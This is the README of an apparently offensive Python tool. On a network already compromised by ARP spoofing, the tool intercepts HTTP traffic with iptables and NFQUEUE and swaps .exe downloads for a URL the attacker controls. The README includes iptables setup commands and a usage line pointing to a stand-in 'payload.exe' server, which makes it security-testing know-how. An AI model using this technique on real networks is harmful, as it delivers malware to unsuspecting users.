# 🧩 Code Injector

A **Python 3** network interception utility that monitors unencrypted HTTP traffic via `NFQUEUE` and redirects `.exe` download requests to a custom URL.

## ✨ What It Does

* **NFQUEUE Packet Inspection:** Intercepts live network traffic routed through Linux `iptables` queues.

* **Download Request Detection:** Identifies unencrypted HTTP executable (`.exe`) download requests.

* **Custom URL Redirection:** Redirects target download traffic to a specified URL (`-u` / `--url`).

## 🛠️ Requirements

* **🐍 Python:** Python 3

* **🐧 Operating System:** Linux with `iptables` and `NFQUEUE` support

* **🔐 Permissions:** Root / `sudo` privileges

* **📦 Dependencies:** Install required packages from `requirements.txt`

```
pip install -r requirements.txt

```

## 🔧 Setup

Configure an `iptables` rule to send traffic to `NFQUEUE` before running the script:

```
# For a remote target (after ARP spoofing):
sudo iptables -I FORWARD -j NFQUEUE --queue-num 0

# For local machine testing:
sudo iptables -I OUTPUT -j NFQUEUE --queue-num 0

```

## 🚀 Usage

Run the tool with `sudo` and pass your redirect target URL (`-u` / `--url`):

```
sudo python3 code_injector.py -u http://your-server.com/payload.exe

```

| Flag | Option | Description | 
| ----- | ----- | ----- | 
| 🌐 `-u` | `--url` | URL to redirect `.exe` downloads to | 

## 🧹 Cleanup

Flush the `iptables` rules when you are finished:

```
sudo iptables --flush

```

## 📝 Notes

* ⚠️ **Root Required:** Must be executed with `sudo` / root privileges to bind to `NFQUEUE` and manage `iptables`.

* 🔓 **HTTP Only:** Only affects unencrypted HTTP traffic (port `80`); HTTPS connections are not modified.

* 🖥️ **Linux Only:** Relies on Linux `iptables` and `NFQUEUE`.

* 🔒 **Authorized Testing Only:** Use strictly in lab environments or on networks where you have explicit permission.